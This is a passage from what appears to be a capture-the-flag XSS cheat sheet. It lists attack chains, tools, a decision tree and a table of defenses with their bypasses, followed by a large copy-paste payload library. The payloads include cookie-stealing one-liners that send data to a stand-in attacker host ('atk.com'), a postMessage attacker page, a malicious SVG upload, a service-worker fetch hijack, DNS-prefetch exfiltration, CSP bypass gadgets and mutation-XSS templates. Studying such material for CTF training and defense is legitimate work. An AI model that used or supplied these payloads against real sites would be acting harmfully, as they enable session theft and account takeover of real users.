9. **Service Worker registration** via stored XSS → persistent.
10. **SVG upload + direct nav** → XSS in target origin.
11. **JSON content-type confusion** — server returns JSON, browser sniffs HTML.
12. **CSS injection exfil** of CSRF token in form input attribute.
13. **postMessage broadcast** of cookie from extension content script.
14. **window.name persistence** across navigation → DOM XSS chain.
15. **CSP `'strict-dynamic'` bypass via nonce-reuse** when nonce is static across requests.
16. **Trusted Types bypass via existing policy reachable from gadget**.
17. **iframe srcdoc + onload** for nested XSS bypass.
18. **AngularJS CSTI on old CDN-allowlisted version** despite strong CSP.
19. **Self-XSS + clickjacking** to elevate.
20. **Self-XSS + cookie tossing** from subdomain.
21. **HTML email client XSS** (Outlook-style).
22. **PDF JS execution** in legacy renderer.
23. **MathML XSS** in unfamiliar XML namespace.
24. **HTML injection only (no JS) → CSS exfil** via attribute selectors.
25. **Dangling markup img.src=// for cookie leak** under CSP-`'none'`.
26. **Mutation XSS in noscript context** vs DOMPurify.
27. **innerHTML sink in React `dangerouslySetInnerHTML`** with controllable prop.
28. **WebSocket message XSS** — bot connects + receives crafted msg.
29. **Cross-window-name via opener** → DOM XSS.
30. **Service worker fetch hijack** for persistent XSS across origin.

---

## 16. Tools

| Tool                       | Use                                                              |
|----------------------------|------------------------------------------------------------------|
| **Burp Suite**             | Repeater + Intruder + Match-and-replace                          |
| **Burp DOM Invader**       | Automatic DOM-XSS source/sink finder (in Burp Browser).          |
| **xsstrike**               | Reflected + DOM XSS scanner with WAF detection.                  |
| **xsshunter**              | Blind XSS callback service.                                       |
| **XSS Hunter Express**     | Self-hosted blind XSS.                                            |
| **Burp Collaborator**      | OOB callback.                                                     |
| **interactsh-client**      | Self-hosted OOB.                                                  |
| **postMessage Tracker**    | Burp ext — logs postMessage events.                              |
| **CSP Evaluator** (Google) | Audit CSP.                                                        |
| **CSP Auditor** (Burp)     | Burp ext.                                                        |
| **HTML Purify Tester**     | Test DOMPurify versions vs payloads.                             |
| **PortSwigger XSS labs**   | 30+ practice labs.                                               |
| **PortSwigger XSS cheatsheet** | https://portswigger.net/web-security/cross-site-scripting/cheat-sheet — gold standard. |
| **HackTricks /pentesting-web/xss-cross-site-scripting** | Reference.                            |
| **PayloadsAllTheThings/XSS Injection** | Reference.                                          |
| **xssor**                  | Online encoder/decoder.                                           |
| **CyberChef**              | Encoding chains.                                                 |
| **HTML5 Security Cheatsheet** (html5sec.org) | Old but useful.                              |

### 16.1 One-liners

```bash
# Scan with xsstrike
python xsstrike.py -u 'https://target.com/search?q=FUZZ'

# Burp Intruder with PortSwigger XSS payload list
# Drop in known polyglots

# Test DOM XSS with DOM Invader
# Open https://portswigger.net/dom-invader → install → use Burp Browser

# Blind XSS payload
<script src=//yourxsshunter.com/x.js></script>
```

---

## 17. Decision tree (top-down per challenge)

```
1. Find reflection (input → output): inject canary "><x>; observe encoding
   ↓
2. Identify context (§2):
   ├─ HTML body / tag → pick from §2.1 or §3
   ├─ Attribute → §2.2 break-out
   ├─ JS string / template → §2.3
   ├─ URL/href → §2.4
   ├─ CSS → §2.5 / §5.6 dangling markup
   └─ JSON/SVG/MathML → §2.6-§2.8
   ↓
3. Filter test: send raw `<script>`. If blocked, escalate:
   ├─ Tag bypass §4.1
   ├─ Keyword bypass §4.2 (e.g., alert blocked → top['ale'+'rt'])
   ├─ Quote/paren bypass §4.3-§4.4
   ├─ Polyglot §4.11
   ↓
4. CSP check (look at response headers):
   ├─ No CSP / Report-Only → §13 exfil straight
   ├─ unsafe-inline → direct script
   ├─ nonce-only → §5.5 base-uri inject + relative path; or nonce reuse
   ├─ strict-dynamic + nonce → §5.5 / §5.7 SVG-use; or DOM clobbering of nonced script src
   ├─ self-only → §5.3 JSONP / §5.4 AngularJS CSTI / .js upload
   ├─ allowlists CDN → JSONP/AngularJS on that CDN
   ├─ none → §5.6 dangling markup
   ↓
5. Trigger (who runs it):
   ├─ Self → not useful alone — chain
   ├─ URL ship to admin bot → reflected/DOM
   ├─ Stored → bot views your page
   ├─ postMessage / window.name → cross-origin from your page
   ↓
6. Exfil (§13):
   ├─ Cookies → fetch attacker
   ├─ localStorage → btoa(JSON.stringify(localStorage))
   ├─ Auth → fetch /me with credentials, then leak
   ├─ HttpOnly cookies → can't read, but can FETCH internal endpoints with credentials
   ├─ No HTTP egress → DNS prefetch / Image.src to wildcard DNS
   ↓
7. Combine all above into single payload, host on attacker server, ship URL to bot.
```

---

## 18. Defense → bypass quick map

| Defense                                              | Bypass                                                |
|------------------------------------------------------|-------------------------------------------------------|
| HTML-escape on output                                | Find context where escape isn't applied (attribute / URL / JS string) |
| Strict CSP `script-src 'self'`                       | JSONP / file upload / AngularJS gadget                |
| Strict CSP + nonce                                   | base-uri injection; nonce reuse                       |
| DOMPurify                                            | Version-specific mutation CVE                         |
| Trusted Types                                        | Existing policy reachable; DOM clobbering             |
| HttpOnly cookies                                     | Steal session via fetch-with-credentials              |
| HSTS                                                 | No XSS impact                                          |
| SameSite cookies                                     | XSS still runs in same-site; cookies still attached   |
| WAF blocking `<script>`                              | event handlers / SVG / encoding                       |
| WAF blocking `alert`                                 | Unicode escapes, `top['ale'+'rt']`                    |
| Length limit                                          | `<svg/onload=top.name>` + set name in attacker page   |
| Output encoding always HTML-entity                   | DOM sinks; postMessage; window.name                   |
| Sanitize-html allowlist tags                         | DOM clobbering; mutation in allowed tags              |
| Markdown safe-mode                                   | Link with `javascript:` URI; image with same         |

---

## 19. Payload library (copy-paste, organized)

### 19.1 Universal first-try

```html
"><img src=x onerror=alert(1)>
"><svg onload=alert(1)>
'><img src=x onerror=alert(1)>
<svg onload=alert(1)>
<details open ontoggle=alert(1)>
<img src=x onerror=alert(1)>
<input autofocus onfocus=alert(1)>
javascript:alert(1)
```

### 19.2 The famous polyglot

```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

### 19.3 Cookie exfil one-liner

```html
<script>fetch('http://atk.com/?c='+document.cookie)</script>
<img src=x onerror="fetch('http://atk.com/?c='+document.cookie)">
<svg onload="fetch('http://atk.com/?c='+document.cookie)">
```

### 19.4 No-quote, no-paren, no-script payload

```html
<svg><animate onbegin=alert`1` attributeName=x dur=1s>
```

### 19.5 CSP-strict-dynamic base-uri inject

```html
<base href="//atk.com/">
```

(Then any relative `<script src>` loads from atk.com.)

### 19.6 CSP-allowlist AngularJS gadget

```html
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script>
<div ng-app ng-csp>
  {{constructor.constructor('alert(1)')()}}
</div>
```

### 19.7 Dangling markup img-leak (no JS)

```html
<img src="http://atk.com/log?leak=
```

### 19.8 CSS-based form-value exfil

```css
input[name=csrf][value^=a]{background:url(http://atk/?c=a)}
input[name=csrf][value^=b]{background:url(http://atk/?c=b)}
...
input[name=csrf][value^=aa]{background:url(http://atk/?c=aa)}
...
```

(Iterate alphabet × position. Many CTFs have a generator script.)

### 19.9 DOM XSS via hash

```
https://target.com/page#<img src=x onerror=alert(1)>
```

### 19.10 postMessage XSS sender (attacker page)

```html
<iframe src="https://target.com/page" id=t></iframe>
<script>
const f = document.getElementById('t');
f.onload = () => f.contentWindow.postMessage(
  '<img src=x onerror="fetch(\'http://atk.com/?c=\'+document.cookie)">',
  '*'
);
</script>
```

### 19.11 SVG upload

```svg
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
  <script>fetch('http://atk/?c='+document.cookie)</script>
</svg>
```

### 19.12 DOM clobbering for script src

```html
<a id=config href="//atk.com/x.js"></a>
<!-- script reads config.href, sets script.src -->
```

### 19.13 Service worker XSS persistence

```javascript
navigator.serviceWorker.register('/uploads/sw.js');
```

Where `sw.js` (your upload) intercepts every fetch.

```javascript
self.addEventListener('fetch', e => {
  e.respondWith(fetch('http://atk/?u='+e.request.url).then(r=>r));
});
```

### 19.14 Blind XSS

```html
"><script src=//yourcollab.com/x.js></script>
"><svg onload=eval(unescape(/fetch%28%27http%3A%2F%2Fcollab.com%2F%3Fc%3D%27%2Bdocument.cookie%29/.source))>
```

### 19.15 Filter-bypass arsenal

```html
<svg/onload=alert(1)>                          (slash sep)
<img/src=x/onerror=alert(1)>                   (slash sep)
<iframe src="javascript:alert(1)">             (URL context)
<a href="javascript:alert(1)">CLICK</a>
<form action=javascript:alert(1)><input type=submit>
<isindex action=javascript:alert(1) type=submit value=X>
<svg><script>alert(1)</script></svg>
<svg><foreignObject><body><iframe srcdoc="<script>alert(1)</script>">
<svg><animate attributeName=href values=javascript:alert(1) /></svg>
<math><maction xlink:href="javascript:alert(1)">x</maction></math>
<table background=javascript:alert(1)>         (legacy)
<body background=javascript:alert(1)>          (legacy)
```

### 19.16 Encoding ladder

```html
%3Cscript%3Ealert(1)%3C%2Fscript%3E
%253Cscript%253Ealert(1)%253C%252Fscript%253E
&lt;script&gt;alert(1)&lt;/script&gt;
&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;
&#60;script&#62;alert(1)&#60;/script&#62;
<script>alert(1)</script>
\x3cscript\x3ealert(1)\x3c/script\x3e
```

### 19.17 JS encoding (when in script context)

```javascript
alert(1)                                    → alert(1)
\x61lert(1)                                      → alert(1)
window['alert'](1)
window['\x61lert'](1)
this['alert'](1)
top['alert'](1)
```

### 19.18 No-alphabetic-chars payload (JSFuck-style proof)

```javascript
[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]]
```

(JSFuck `[]()!+` only. Useful when alphabetics filtered.)

### 19.19 OOB DNS exfil (no HTTP)

```javascript
const data = btoa(document.cookie).replace(/[^a-z0-9]/gi,'').substr(0,60);
const link = document.createElement('link');
link.rel = 'dns-prefetch';
link.href = '//' + data + '.atk.com';
document.head.appendChild(link);
```

### 19.20 Persistent attack via iframe

```html
<iframe src=//atk.com/persist.html sandbox="allow-scripts allow-same-origin">
```

### 19.21 Mutation XSS templates

```html
<svg><p><style><a id="</style><img src=x onerror=alert(1)>">
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<math><mtext><option><FAKEFAKE><option></option><mglyph><svg><mtext><textarea><a title="</textarea><img src=x onerror=alert(1)>">
```

---

## 20. Pre-attack recon checklist (every challenge)

1. **Identify all reflections** — every input → response. Mark each with a unique canary.
2. **For each reflection: identify the context** (HTML, attr, JS string, URL, CSS, JSON).
3. **Identify filter behavior**: send `<`, `>`, `"`, `'`, `=`, ` `, `(`, `)` individually.
4. **Identify encoding**: HTML-entity, URL, JS-escape? Where applied / not applied.
5. **Read CSP** in response headers. Parse each directive.
6. **Look for `nonce`, `unsafe-inline`, `strict-dynamic`, `'self'`, allowed CDNs.**
7. **Check `Content-Type`**: HTML, JSON, plaintext. Browser sniff matters.
8. **Find the trigger surface**: admin bot? URL shortener? challenge-provided "submit URL"?
9. **Identify exfil channel**: HTTP egress allowed? DNS? WebSocket?
10. **Look for sanitizer**: DOMPurify version, sanitize-html.
11. **Look for source maps** (`.js.map`) — reveals client-side sanitization logic.
12. **Test postMessage listeners** in browser console.
13. **Test DOM sinks** via DOM Invader.
14. **Identify flag location**: `document.cookie`? `localStorage`? `/api/flag`? `/admin/users`?
15. **Plan the chain**: payload → fires in bot session → reads flag → exfils to attacker.

---

## 21. One-request fingerprint spray

A single canary that probes multiple contexts:

```
PROBE_<svg/onload=alert(1)>"</'><img/src=x/onerror=alert(1)>";alert(1);`${alert(1)}`{{constructor.constructor('alert(1)')()}}javascript:alert(1)
```

Submit, observe encoding/escaping per char. Identifies:
- Which chars are escaped.
- Which tags/keywords are filtered.
- Which contexts the canary lands in (sometimes multiple).
- Whether DOM-side JS interprets it (AngularJS CSTI).

---

## 22. Common gotchas & one-liners

- **`alert(1)` is for PoC** — CTF needs flag exfil. Use `fetch(...)` immediately.
- **`Image.src` is more reliable than `fetch`** under restrictive CSP (img-src often more permissive than connect-src).
- **`navigator.sendBeacon`** is async + survives navigation; great for "hit and run".
- **Always URL-encode the cookie before exfil** — special chars break URLs.
- **`location` assignment fires nav**; combine with image-load + microsec delay.
- **For admin-bot CTFs**: bot usually visits *exactly* the URL you submit, then leaves. Your exploit fires in <500ms; exfil must complete in that window.
- **Use `navigator.sendBeacon` to survive page-close** before bot navigates away.
- **localStorage / sessionStorage** are not accessible cross-origin from your XSS unless XSS lands in target origin.
- **HttpOnly is NOT a defense against XSS** — it just blocks `document.cookie`. You still control `fetch` with cookies attached.
- **For `<base href>` CSP bypass**: must be inserted *before* the nonced script tag in the DOM order. HTML hoisted `<base>` is the goal.
- **AngularJS expressions run as JS without script tags** — that's the magic for CSP-strict bypass via CDN allowlist.
- **`<svg/onload=alert(1)>`** is the most universal one-shot payload.
- **`onfocus` + `autofocus`** fires on page load without interaction.
- **Polyglots win when context is unclear** — when in doubt, use the famous polyglot.
- **`document.write` after page load** wipes the page — use `innerHTML` instead.
- **Service workers persist across navigation** — register one for indefinite hijack.
- **WebSocket eavesdrop on admin** — if app uses WS, hijack the connection in XSS context.
- **CSP `connect-src` blocks fetch but not image** — exfil via `<img src=>`.
- **Burp DOM Invader** auto-finds sinks/sources — start with it.
- **Read source maps**: `app.js.map` is gold for client-side logic + sanitizer config.
- **window.name persists across navigations** — great for relay of long payloads.
- **`opener` reference** for navigating attacker page from victim window.
- **For CSP-strict + Trusted Types**: look for an existing policy you can satisfy (often `googleTagManager`).
- **CSP `'unsafe-eval'`** is rare but if present: `setTimeout('alert(1)',0)` etc. unblock.
- **CSP `'unsafe-hashes'`** allows specific inline event handlers by hash — if a needed hash matches, use that handler.
- **Mutation XSS testing**: paste payload into the *exact* sanitizer the app uses (often available in `node_modules` if source leaked) and observe output.
- **For React `dangerouslySetInnerHTML`**: any string with `<script>` is stripped on hydration, but `<img src=x onerror>` works.
- **For Vue `v-html`**: same as React — but `<img src=x onerror>` works.
- **CSS-only exfil** runs even on `script-src 'none'` — viable when nothing else works.
- **Self-XSS + cookie tossing** from subdomain XSS is a real chain — see csrf.md §2.5.
- **Save your polyglot collection** — copy-paste during a CTF.

---

## 23. Sources / further reading (keep offline)

- **PortSwigger Web Security Academy — XSS labs** (~30 labs covering reflected, stored, DOM, mXSS, CSP bypass).
- **PortSwigger XSS Cheatsheet** (portswigger.net/web-security/cross-site-scripting/cheat-sheet) — interactive, every tag + event.
- **HackTricks /pentesting-web/xss-cross-site-scripting** — broad reference.
- **PayloadsAllTheThings/XSS Injection** — payload list.
- **html5sec.org** — legacy but useful for old contexts.
- **DOMPurify CVE list** + CHANGELOG (cure53/DOMPurify GitHub).
- **OWASP XSS Filter Evasion Cheat Sheet**.
- **CSP Evaluator** (csp-evaluator.withgoogle.com).
- **Google CSP Whitelist Bypass research** — Lukas Weichselbaum.
- **XSS Auditor and other browser defenses retrospective**.
- **Mario Heiderich / Cure53** research papers.
- **Gareth Heyes — "JavaScript for Hackers"** (book; PortSwigger).
- **Burp DOM Invader documentation**.
- **xsshunter.com docs**.
- **xsstrike GitHub** (s0md3v/XSStrike).
- **HackerOne disclosed reports** — search "XSS", "DOMXSS", "CSP bypass". GitHub, Twitter, Yahoo disclosures are gold.
- **PortSwigger Top 10 Web Hacking Techniques** — XSS / CSP / DOM clobbering research wins yearly.
- **PortSwigger blog** — `Bypassing DOMPurify` posts, `Trusted Types` posts.
- **Real-World CTF, DiceCTF, SekaiCTF, N1CTF, 0CTF, GoogleCTF** writeups featuring XSS chains.
- **HackTheBox archives** — search "XSS", "CSP".
- **PortSwigger DOM XSS sinks list**.
- **Google Bug Hunters blog** — CSP gadget research.

---

**Print this. Drill the §2 context table + §5 CSP bypass map until you can pick the right payload class in <30 seconds. Hard XSS CTF = the same `"><img src=x onerror=fetch('//atk?c='+document.cookie)>` you already know, behind one more CSP layer. JSONP + AngularJS-CSTI + base-uri-injection + DOM-clobbering = 80% of CTF CSP bypasses. CSS-only exfil + dangling markup save you when ALL JS is blocked.**
